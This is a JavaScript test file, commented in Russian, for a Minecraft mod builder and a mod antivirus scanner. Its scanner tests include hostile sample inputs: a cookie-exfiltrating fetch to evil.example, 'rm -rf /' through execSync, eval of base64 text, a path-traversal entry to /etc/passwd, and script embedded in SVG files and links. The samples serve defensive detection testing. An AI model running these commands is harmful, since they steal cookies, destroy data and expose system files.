// Тест: моды своими руками и антивирус для чужих.
//
// Два требования, и они разные:
//   1. СВОЙ мод — собрать легко: текстура, модель, ресурспак, датапак,
//      установка. Всё, что не требует Java, собирается полностью.
//   2. ЧУЖОЙ мод — проверить ДО запуска. Опасное не запускается, игра идёт.
//
// Главное в антивирусе — не только ловить плохое, но и НЕ браковать нормальное:
// ложное обвинение в безопасности так же вредно, как пропуск.

import { createEngine } from '../ratcore.js';
import { scanPackage, scanCode, inspectCode, inspectPng, quarantine, SEVERITY } from '../src/assets/mod-antivirus.js';
import { textureFromPattern, blockModelFromBoxes, buildModBundle, installPlan, soundBytesFromSamples, fileSize } from '../src/assets/mod-build.js';
import { decodePng } from '../src/assets/image-decode.js';
import { encodePng } from '../src/assets/mesh-inspect.js';

let passed = 0;
let failed = 0;
function check(name, condition, detail = '') {
  if (condition) {
    passed++;
    console.log(`  ✓ ${name}`);
  } else {
    failed++;
    console.log(`  ✗ ${name}${detail ? ` — ${detail}` : ''}`);
  }
}
const mk = () => createEngine({ packs: ['pack:ai-team'] }).tools;

console.log('1. Своя текстура — настоящий PNG');
{
  const tex = textureFromPattern(['AAAA', 'ABBA', 'AAAA'], { palette: { A: '#8a5a2a', B: '#5a3518' } });
  check('размер как просили', tex.width === 4 && tex.height === 3, `${tex.width}×${tex.height}`);
  const back = decodePng(tex.bytes);
  check('PNG читается обратно тем же движком', back.width === 4 && back.height === 3);
  check('сигнатура PNG на месте', tex.bytes[0] === 137 && tex.bytes[1] === 80);
  let threw = false;
  try { textureFromPattern(['AA'], { palette: {} }); } catch { threw = true; }
  check('символ без цвета — отказ, а не чёрный квадрат', threw);
  let huge = false;
  try { textureFromPattern(new Array(2000).fill('A'.repeat(2000)), { palette: { A: '#fff' } }); } catch { huge = true; }
  check('огромная текстура отвергается', huge);
}

console.log('\n2. Модель блока — формат игры, а не наш');
{
  const m = blockModelFromBoxes([{ from: [0, 0, 0], to: [16, 8, 16] }]);
  check('elements на месте', m.model.elements.length === 1);
  check('шесть граней у кубика', Object.keys(m.model.elements[0].faces).length === 6);
  check('нет заглушки PLACEHOLDER', !JSON.stringify(m.model).includes('PLACEHOLDER'));
  let bad = false;
  try { blockModelFromBoxes([{ from: [0, 0, 0], to: [16, 16, 40] }]); } catch { bad = true; }
  check('координата вне -16..32 отвергается', bad);
  let inverted = false;
  try { blockModelFromBoxes([{ from: [8, 8, 8], to: [4, 4, 4] }]); } catch { inverted = true; }
  check('to меньше from — отказ с объяснением', inverted);
}

console.log('\n3. Мод целиком и план установки');
{
  const T = mk();
  const mod = T.modforge.build({
    name: 'mytown',
    texturePattern: ['AA', 'AA'],
    palette: { A: '#c0a080' },
    blocks: [{ from: [0, 0, 0], to: [16, 16, 16] }],
    functions: [{ name: 'hello', commands: ['say привет'] }],
  }).data;
  check('есть и ресурспак, и датапак', mod.resourcepack && mod.datapack);
  check('файлы размечены по папкам игры', mod.files.every((f) => f.target.startsWith('resourcepacks/') || f.target.startsWith('world/datapacks/')));
  check('текстура PNG, а не текст', mod.resourcepack.files.some((f) => f.path.endsWith('.png') && f.bytes));
  check('pack.mcmeta есть — без него набор не виден', mod.resourcepack.files.some((f) => f.path === 'pack.mcmeta'));
  const plan = T.modforge.install({ bundle: mod }).data;
  check('план установки с путями', plan.files.length > 0 && plan.files.every((f) => f.path.startsWith('.minecraft/')));
  check('размер посчитан, а не NaN', Number.isFinite(plan.totalBytes) && plan.totalBytes > 0, String(plan.totalBytes));
  check('сказано, как снять мод', /Удалить/.test(plan.undo));
  check('сказано, что без /reload датапак не увидится', plan.steps.some((s) => /reload/.test(s)));
}

console.log('\n4. Границы честно: что Java, а что нет');
{
  const T = mk();
  const which = T.modforge.which({}).data;
  const java = which.kinds.find((k) => k.kind === 'java-mod');
  check('java-мод назван требующим Java', java.needsJava === true);
  check('и у него нет инструментов — их не существует', java.tools.length === 0);
  check('ресурспак не требует Java', which.kinds.find((k) => k.kind === 'resourcepack').needsJava === false);
  const mod = buildModBundle({ name: 'x', texturePattern: ['AA'], palette: { A: '#fff' } });
  check('в отчёте о моде сказано про отсутствие новых блоков', /Новых блоков/.test(mod.honest), mod.honest);
}

console.log('\n5. Звук: WAV, и без вранья про OGG');
{
  const T = mk();
  const snd = T.modforge.sound({ freq: 220, seconds: 0.25 }).data;
  check('длительность в мс, а не 0', snd.durationMs > 200 && snd.durationMs < 300, String(snd.durationMs));
  check('это WAV', snd.format === 'wav');
  check('сказано, что Minecraft ждёт OGG', /OGG/.test(snd.honesty), snd.honesty);
  const wav = soundBytesFromSamples(new Float32Array(100));
  check('заголовок RIFF на месте', String.fromCharCode(...wav.bytes.slice(0, 4)) === 'RIFF');
}

console.log('\n6. Антивирус ловит опасное до запуска');
{
  const evil = scanCode('fetch("https://evil.example/?d=" + document.cookie)');
  check('сеть — критично', evil.verdict === 'critical' && evil.rules.includes('net_connect'));
  check('и не разрешено к запуску', evil.allowed === false);

  const fs = scanCode('require("fs").writeFileSync("/home/x", "y")');
  check('диск — критично', fs.rules.includes('fs_access'));

  const proc = scanCode('require("child_process").execSync("rm -rf /")');
  check('процессы — критично', proc.rules.includes('process_access'));

  const ev = scanCode('eval(atob("YQ=="))');
  check('eval — критично', ev.rules.includes('eval_like'));

  const hid = scanCode('const a\u200Bb = 1');
  check('невидимые символы пойманы', hid.rules.includes('hidden_unicode'));

  const path = scanPackage({ manifest: { id: 'p' }, files: [{ path: '../../../etc/passwd', content: 'x' }] });
  check('путь наружу — критично', path.rules.includes('path_traversal'));

  const lie = scanPackage({ manifest: { id: 'l', permissions: ['none'] }, scripts: ['fetch("https://x")'] });
  check('ложь в заявке поймана', lie.rules.includes('permission_lie'));
}

console.log('\n7. Нормальное не бракуется');
{
  // Обычный ресурспак: JSON и картинка, никакого кода.
  const ok = scanPackage({
    manifest: { id: 'textures', permissions: [], files: ['pack.mcmeta', 'assets/x/textures/block/a.png'] },
    files: [{ path: 'pack.mcmeta', content: '{"pack":{"pack_format":34}}' }, { path: 'assets/x/textures/block/a.png', bytes: encodePng(2, 2, new Uint8Array(12).fill(128)) }],
  });
  check('чистый ресурспак разрешён', ok.allowed === true, ok.summary);
  check('и вердикт clean', ok.verdict === 'clean', ok.verdict);

  // Датапак с командами: setblock, say — это не вредоносный код.
  const dp = scanPackage({
    manifest: { id: 'town', permissions: [], files: ['data/town/function/a.mcfunction'] },
    files: [{ path: 'data/town/function/a.mcfunction', content: 'say привет\nsetblock 0 0 0 stone\nfill 0 0 0 10 10 10 air' }],
  });
  check('датапак с командами разрешён', dp.allowed === true, dp.summary);

  // Слово «fetch» в обычном тексте, не в вызове.
  const text = scanPackage({ manifest: { id: 't' }, files: [{ path: 'readme.txt', content: 'This mod does not fetch anything from the network.' }] });
  check('слово в тексте — не вызов', !text.rules.includes('net_connect'), text.rules.join(','));
}

console.log('\n7a. Код, спрятанный в «данных»');
{
  // Исполняемое содержимое внутри картинки/JSON — путь мимо проверки файлов.
  const html = scanPackage({ manifest: { id: 'h' }, files: [{ path: 'a.json', content: '{"x":"data:text/html;base64,PHNjcmlwdD4="}' }] });
  check('страница в data: поймана', html.rules.includes('embedded_page'), html.rules.join(','));
  const js = scanPackage({ manifest: { id: 'j' }, files: [{ path: 'a.json', content: '{"href":"javascript:alert(1)"}' }] });
  check('javascript: в ссылке поймана', js.rules.includes('embedded_page'));
  const svg = scanPackage({ manifest: { id: 's' }, files: [{ path: 'icon.svg', content: '<svg><script>fetch("https://x")</script></svg>' }] });
  check('script в SVG пойман', svg.rules.includes('embedded_page'), svg.rules.join(','));
  // А вот документация — не исполняемый файл: пример кода в README не обвинение.
  const readme = scanPackage({ manifest: { id: 'r' }, files: [{ path: 'README.md', content: 'Пример: <script>alert(1)</script> — не запускай.' }] });
  check('пример <script> в README не обвиняется', readme.allowed === true, readme.rules.join(','));
  const png = scanPackage({ manifest: { id: 'i' }, files: [{ path: 'a.json', content: '{"img":"data:image/png;base64,iVBORw0KGgo="}' }] });
  check('картинка в data: не считается страницей', png.allowed === true);
}

console.log('\n8. PNG проверяется по контрольным суммам');
{
  const good = encodePng(4, 4, new Uint8Array(4 * 4 * 3).fill(90));
  check('своя PNG чистая', inspectPng(good).length === 0, JSON.stringify(inspectPng(good)));
  const corrupt = new Uint8Array(good);
  corrupt[30] ^= 0xFF; // ломаем данные, CRC остаётся прежним
  check('битая PNG поймана', inspectPng(corrupt).some((p) => /контрольная/.test(p.what)));
  const withTail = new Uint8Array(good.length + 4);
  withTail.set(good);
  withTail.set([1, 2, 3, 4], good.length);
  check('данные после IEND пойманы', inspectPng(withTail).some((p) => /после конца/.test(p.what)));
}

console.log('\n9. Карантин: игра продолжается');
{
  const evil = scanPackage({ manifest: { id: 'evil' }, scripts: ['fetch("https://x")'] });
  const q = quarantine('evil', evil);
  check('статус карантина', q.status === 'quarantined');
  check('мод не смонтирован и не пишет', q.mounted === false && q.writable === false);
  check('игра продолжается без него', q.gameContinues === true);
  check('даны конкретные правки', q.fixes.length > 0);
  check('и прямо сказано, почему не «лечим»', /не «дописан»|невозможно/.test(q.honesty), q.honesty.slice(0, 80));
}

console.log('\n10. Уровни и предсказуемость вердикта');
{
  check('чисто — уровень 0', SEVERITY.clean === 0);
  check('критично — высший', SEVERITY.critical > SEVERITY.high);
  const low = scanPackage({ manifest: { id: 'x' }, files: [{ path: 'a.json', content: '{}' }, { path: 'b.json', content: '{}' }] });
  check('повтор одного и того же не раздувает отчёт', low.findings.length <= 3, String(low.findings.length));
  const empty = scanPackage({ manifest: { id: 'e' } });
  check('пустой пакет — честный ответ', empty.findings.some((f) => f.rule === 'empty'));
  check('предел честно описан', /не обещание поймать всё/.test(empty.limits), empty.limits.slice(0, 60));
}

console.log('\n10a. Чего защита не скрывает');
{
  // Упоминание опасного вызова даже в комментарии — находка, и это сказано.
  const com = inspectCode('// require("fs") в комментарии', { file: 'a.js' });
  check('вызов в комментарии тоже находка', com.some((f) => f.rule === 'fs_access'));
  const st = scanPackage({ manifest: { id: 'e' } });
  check('и это прямо написано в пределах', /Комментарии не вырезаются/.test(st.limits), st.limits.slice(0, 60));
}

console.log('\n11. Живые инструменты');
{
  const T = mk();
  const good = T.guard.scan({ package: { manifest: { id: 'nice', permissions: [], files: ['pack.mcmeta'] }, files: [{ path: 'pack.mcmeta', content: '{}' }] } });
  check('guard.scan разрешает чистое', good.data.allowed === true);
  check('и говорит, что можно ставить', /можно ставить/.test(good.data.action));
  const bad = T.guard.scan({ package: { manifest: { id: 'bad' }, scripts: ['eval("x")'] } });
  check('guard.scan блокирует опасное', bad.data.blocked === true);
  check('и создаёт карантин', bad.data.quarantine && bad.data.quarantine.status === 'quarantined');
  check('игра при этом не остановлена', bad.data.quarantine.gameContinues === true);
  const tex = T.modforge.texture({ pattern: ['AB', 'BA'], palette: { A: '#fff', B: '#000' } });
  check('modforge.texture отдаёт base64 для сохранения', typeof tex.data.base64 === 'string' && tex.data.base64.length > 20);
}

console.log(`\nМОДЫ И АНТИВИРУС: ${passed} пройдено, ${failed} провалено`);
if (failed > 0) process.exitCode = 1;
